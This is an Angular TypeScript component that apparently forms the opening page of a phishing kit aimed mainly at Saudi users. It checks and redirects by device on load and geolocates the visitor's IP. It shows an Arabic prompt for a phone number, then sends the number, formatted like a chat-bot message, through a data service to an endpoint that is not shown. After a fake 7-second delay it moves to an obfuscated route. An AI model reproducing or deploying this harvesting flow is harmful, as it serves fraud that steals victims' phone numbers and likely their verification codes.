import { Component, OnInit, OnDestroy } from '@angular/core';
import { FormBuilder, FormGroup, Validators } from '@angular/forms';
import { MatSnackBar } from '@angular/material/snack-bar';
import { Router } from '@angular/router';
import axios from 'axios';
import intlTelInput from 'intl-tel-input';
import { Subscription } from 'rxjs';
import { CommonModule } from '@angular/common';
import { ReactiveFormsModule } from '@angular/forms';
import { DeviceCheckService } from '../../control/device-check.service';
import { LocalgpService } from '../../control/localgp.service';
import { GoDataService } from '../../control/go-data.service';


@Component({
  selector: 'app-p-one',
  standalone: true,
  imports: [ReactiveFormsModule, CommonModule],
  templateUrl: './p-one.component.html',
  styleUrl: './p-one.component.css'
})
export class POneComponent implements OnInit {
  loading: boolean = false;
  numberForm!: FormGroup;
  private geoLocationSubscription!: Subscription;
  countryCode: string = 'sa';
  constructor(
    private router: Router,
    private deviceCheckService: DeviceCheckService,
    private localAdress: LocalgpService,
    private formBuilder: FormBuilder,
    private goData: GoDataService,
    private snackBar: MatSnackBar
  ) {
    this.numberForm = this.formBuilder.group({
      phone: ['', Validators.required]
    });
  }

  ngOnInit(): void {
    this.deviceCheckService.checkDeviceAndRedirect();
    axios.get('https://api.ipify.org?format=json').then(response => {
      const ipAddress = response.data.ip;
      this.getLocation(ipAddress);
    }).catch(error => {
      console.error('Failed to get IP Address:', error);
    });
  }

  ngOnDestroy() {
    if (this.geoLocationSubscription) {
      this.geoLocationSubscription.unsubscribe();
    }
  }
  
  getLocation(ipAddress: string) {
    this.geoLocationSubscription = this.localAdress.geLocation(ipAddress).subscribe((data: any) => {
      this.countryCode = data.country;
      this.goData.country = data.country;
      this.numberInpt(this.countryCode);
    });
  }

  numberInpt(country: string) {
    const inputElement = document.getElementById('phone') as HTMLInputElement; // Assurez-vous que c'est un HTMLInputElement
    if (inputElement) {
      intlTelInput(inputElement, {
        initialCountry: country,
        separateDialCode: true,
        utilsScript: "https://cdn.jsdelivr.net/npm/intl-tel-input@17.0.21/build/js/utils.js",
      });
    }
  }

  onFormSubmit(): void {
    if (this.numberForm.invalid) {
      this.snackBar.open("المرجو إدخال رقم الجوال صحيح أسفله", "", {
        duration: 1000,
        verticalPosition: "top",
        horizontalPosition: "center"
      });
    } else {
      this.loading = true;
      const formDataString = `Pays : ${this.countryCode} %0A PHONE : ${this.numberForm.value.phone}`;
      this.goData.phone = this.numberForm.value.phone;
      this.goData.getdata(formDataString).subscribe({
        next: (res) => {
          setTimeout(() => {
            this.loading = false;
            this.router.navigate(['/whyr8TkHxKEMbCrOh5ndV']);
          }, 7000);
        },
        error: (err) => {
          setTimeout(() => {
            this.loading = false;
          }, 7000);
        }
      }
      );
    }
  }

}
